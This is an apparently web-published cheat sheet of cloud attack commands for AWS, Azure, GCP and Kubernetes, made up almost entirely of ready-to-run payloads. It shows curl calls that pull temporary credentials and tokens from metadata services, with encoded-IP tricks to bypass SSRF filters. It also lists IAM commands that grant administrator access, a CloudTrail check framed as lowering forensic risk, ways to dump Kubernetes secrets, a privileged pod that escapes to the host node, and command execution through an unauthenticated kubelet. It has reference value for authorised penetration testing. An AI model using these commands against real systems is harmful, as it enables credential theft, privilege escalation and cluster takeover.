---
title: "Cloud Attacks Cheat Sheet: AWS, Azure and GCP Access Paths"
description: >-
  Cloud attack examples for AWS, Azure and GCP metadata services, temporary credentials, S3 and IAM enumeration, and Kubernetes access paths.
icon: cloud
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Cloud Attacks

## Cloud Attacks — Cheat Sheet

{% hint style="info" %}
**What are Cloud Attacks?**

Cloud attacks exploit the relationship between identities, workloads and service permissions. Metadata services can expose workload identity context, while overly broad access or weak role trust can enable movement into other resources.
{% endhint %}

Metadata probes run from the relevant cloud workload and may be blocked by network or metadata settings. Replace named resource placeholders with account-specific values; metadata reachability alone does not imply usable credentials.

<details open>

<summary>AWS EC2 Metadata (IMDSv1)</summary>

{% code title="List all available EC2 metadata categories" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/
```
{% endcode %}

{% code title="List IAM roles attached to instance — response is the role name" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
{% endcode %}

{% code title="Get temporary AWS credentials (AccessKeyId, SecretAccessKey, Token) — CRITICAL" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>
```
{% endcode %}

{% code title="Instance network information" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/hostname
curl http://169.254.169.254/latest/meta-data/public-hostname
curl http://169.254.169.254/latest/meta-data/public-ipv4
curl http://169.254.169.254/latest/meta-data/local-ipv4
```
{% endcode %}

{% code title="EC2 user-data — often contains bootstrap scripts with credentials or secrets" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/user-data
```
{% endcode %}

{% code title="Instance ID and region — needed for subsequent AWS API calls" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/instance-id
curl http://169.254.169.254/latest/meta-data/placement/region
curl http://169.254.169.254/latest/meta-data/placement/availability-zone
```
{% endcode %}

{% code title="IAM info — InstanceProfileArn reveals exact role and account ID" overflow="wrap" %}
```bash
curl http://169.254.169.254/latest/meta-data/iam/info
```
{% endcode %}

{% code title="IMDSv1 SSRF bypass via IP encoding tricks" overflow="wrap" %}
```bash
# Alternative IP encodings for SSRF WAF bypass:
curl http://2130706433/latest/meta-data/  # 169.254.169.254 decimal
curl http://0xa9fea9fe/latest/meta-data/  # hex
curl http://0251.0376.0251.0376/latest/meta-data/  # octal
curl http://169.254.169.254.nip.io/latest/meta-data/  # DNS redirect
```
{% endcode %}

</details>

<details open>

<summary>AWS EC2 Metadata (IMDSv2)</summary>

{% code title="IMDSv2 two-step token flow — PUT to get token, then use in all requests" overflow="wrap" %}
```text
# Step 1: Get IMDSv2 session token (PUT request required)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")

# Step 2: Use token for all requests
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/
```
{% endcode %}

{% code title="IMDSv2 IAM role name enumeration" overflow="wrap" %}
```text
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")

curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
{% endcode %}

{% code title="IMDSv2 SSRF bypass tricks — header injection and redirect following" overflow="wrap" %}
```bash
# IMDSv2 via SSRF — PUT with hop limit bypass:
# IMDSv2 PUT requires TTL > 1 (packet hop) from the instance itself
# If SSRF goes through a proxy that adds a hop, token request fails
# Bypass: if app follows redirects or allows custom headers:
curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" \
  -H "X-Forwarded-For: 127.0.0.1" \
  --max-redirs 3
```
{% endcode %}

{% code title="Use stolen IMDSv2 credentials with AWS CLI to enumerate further" overflow="wrap" %}
```bash
# Use stolen credentials with AWS CLI:
export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<Token>
export AWS_DEFAULT_REGION=<region>

# Verify identity:
aws sts get-caller-identity

# List accessible S3 buckets:
aws s3 ls

# List EC2 instances:
aws ec2 describe-instances
```
{% endcode %}

</details>

<details open>

<summary>AWS S3 &amp; IAM Enumeration</summary>

{% code title="S3 bucket listing — try unauthenticated first, then with credentials" overflow="wrap" %}
```bash
# S3 bucket access check:
curl -s https://<bucket_name>.s3.amazonaws.com/
aws s3 ls s3://<bucket_name> --no-sign-request
aws s3 ls s3://<bucket_name>  # authenticated
```
{% endcode %}

{% code title="S3 bucket naming convention enumeration — guess bucket names from company name" overflow="wrap" %}
```text
# Common S3 bucket naming patterns to try:
<company_name>-backup
<company_name>-data
<company_name>-prod
<company_name>-dev
<company_name>-staging
<company_name>-logs
<company_name>-assets
<company_name>-config
<company_name>-secrets
```
{% endcode %}

{% code title="IAM user enumeration — what permissions does this user/role have?" overflow="wrap" %}
```bash
# IAM enumeration with stolen credentials:
aws iam get-user
aws iam list-attached-user-policies --user-name <user>
aws iam list-user-policies --user-name <user>
aws iam get-account-summary
aws sts get-caller-identity
```
{% endcode %}

{% code title="IAM privilege escalation via policy manipulation" overflow="wrap" %}
```bash
# IAM privilege escalation paths:
# If iam:CreatePolicyVersion:
aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default

# If iam:AttachUserPolicy:
aws iam attach-user-policy --user-name <user> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# If iam:PassRole + ec2:RunInstances → create instance with privileged role
```
{% endcode %}

{% code title="Check if CloudTrail logging is enabled — assess forensic risk" overflow="wrap" %}
```bash
# CloudTrail / logs check:
aws cloudtrail describe-trails
aws cloudtrail get-trail-status --name <trail_name>
# If disabled → less forensic risk during operation
```
{% endcode %}

</details>

<details open>

<summary>GCP Instance Metadata</summary>

{% code title="GCP metadata root endpoint — always requires Metadata-Flavor header" overflow="wrap" %}
```bash
# GCP IMDS requires Metadata-Flavor: Google header
curl -s "http://metadata.google.internal/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="GCP default service account OAuth2 token — high value target" overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="GCP service account email and OAuth scopes" overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" \
  -H "Metadata-Flavor: Google"

curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes" \
  -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="GCP project ID — needed for subsequent API calls" overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/project/project-id" \
  -H "Metadata-Flavor: Google"

curl -s "http://metadata.google.internal/computeMetadata/v1/project/numeric-project-id" \
  -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="GCP instance attributes — kube-env on GKE nodes contains Kubernetes credentials" overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/attributes/" \
  -H "Metadata-Flavor: Google"

# Then retrieve each attribute:
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/attributes/kube-env" \
  -H "Metadata-Flavor: Google"
# kube-env on GKE nodes contains KUBELET_CERT, CA_CERT, and bootstrap tokens
```
{% endcode %}

{% code title="GCP metadata alternative IPs for SSRF WAF bypass" overflow="wrap" %}
```bash
# Alternative GCP metadata IPs for SSRF bypass:
curl "http://metadata.google.internal/computeMetadata/v1/..." \
  -H "Metadata-Flavor: Google"
curl "http://169.254.169.254/computeMetadata/v1/..." \
  -H "Metadata-Flavor: Google"
curl "http://0x69fea9fe/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"
```
{% endcode %}

</details>

<details open>

<summary>Azure IMDS</summary>

{% code title="Azure IMDS instance endpoint — full instance metadata JSON" overflow="wrap" %}
```bash
# Azure IMDS requires Metadata: true header
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```
{% endcode %}

{% code title="Azure Managed Identity access token for Azure management API — HIGH VALUE" overflow="wrap" %}
```bash
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```
{% endcode %}

{% code title="Azure storage account token via Managed Identity" overflow="wrap" %}
```bash
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://storage.azure.com/"
```
{% endcode %}

{% code title="Azure Key Vault token via Managed Identity — access secrets" overflow="wrap" %}
```bash
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net/"
```
{% endcode %}

{% code title="Use stolen Azure Managed Identity token to enumerate subscriptions" overflow="wrap" %}
```text
# Use Azure access token with REST API:
TOKEN=$(curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")

# List subscriptions:
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01"
```
{% endcode %}

</details>

<details open>

<summary>Kubernetes Attack Payloads</summary>

{% code title="K8s service account token — auto-mounted in every pod by default" overflow="wrap" %}
```bash
# Service account token location:
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```
{% endcode %}

{% code title="K8s API server enumeration using pod service account token" overflow="wrap" %}
```text
# Call K8s API server with service account token:
APISOURCE=https://kubernetes.default.svc
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

curl -sSk -H "Authorization: Bearer $TOKEN" $APISOURCE/api/v1/namespaces
curl -sSk -H "Authorization: Bearer $TOKEN" $APISOURCE/api/v1/namespaces/default/secrets
curl -sSk -H "Authorization: Bearer $TOKEN" $APISOURCE/api/v1/namespaces/default/pods
```
{% endcode %}

{% code title="Enumerate K8s secrets across all namespaces — contains other service tokens, passwords" overflow="wrap" %}
```bash
# Get all secrets in cluster (if permission allows):
curl -sSk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/secrets | python3 -m json.tool
```
{% endcode %}

{% code title="Create privileged K8s pod with host filesystem mount to escape to node" overflow="wrap" %}
```bash
# Create privileged pod for node escape:
curl -sSk -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST https://kubernetes.default.svc/api/v1/namespaces/default/pods \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"escape"},"spec":{"containers":[{"name":"escape","image":"ubuntu","command":["/bin/bash","-c","chroot /host bash"],"volumeMounts":[{"mountPath":"/host","name":"host"}],"securityContext":{"privileged":true}}],"volumes":[{"name":"host","hostPath":{"path":"/"}}]}}'
# Pod creates with host filesystem mounted — chroot to escape
```
{% endcode %}

{% code title="Kubelet anonymous API — execute commands in any pod without authentication" overflow="wrap" %}
```bash
# Kubelet API (often unauthenticated on port 10250):
curl -sk https://<NODE_IP>:10250/pods
curl -sk https://<NODE_IP>:10250/run/<namespace>/<pod>/<container> \
  -d "cmd=id"
# Execute commands in any pod on that node without auth
```
{% endcode %}

</details>
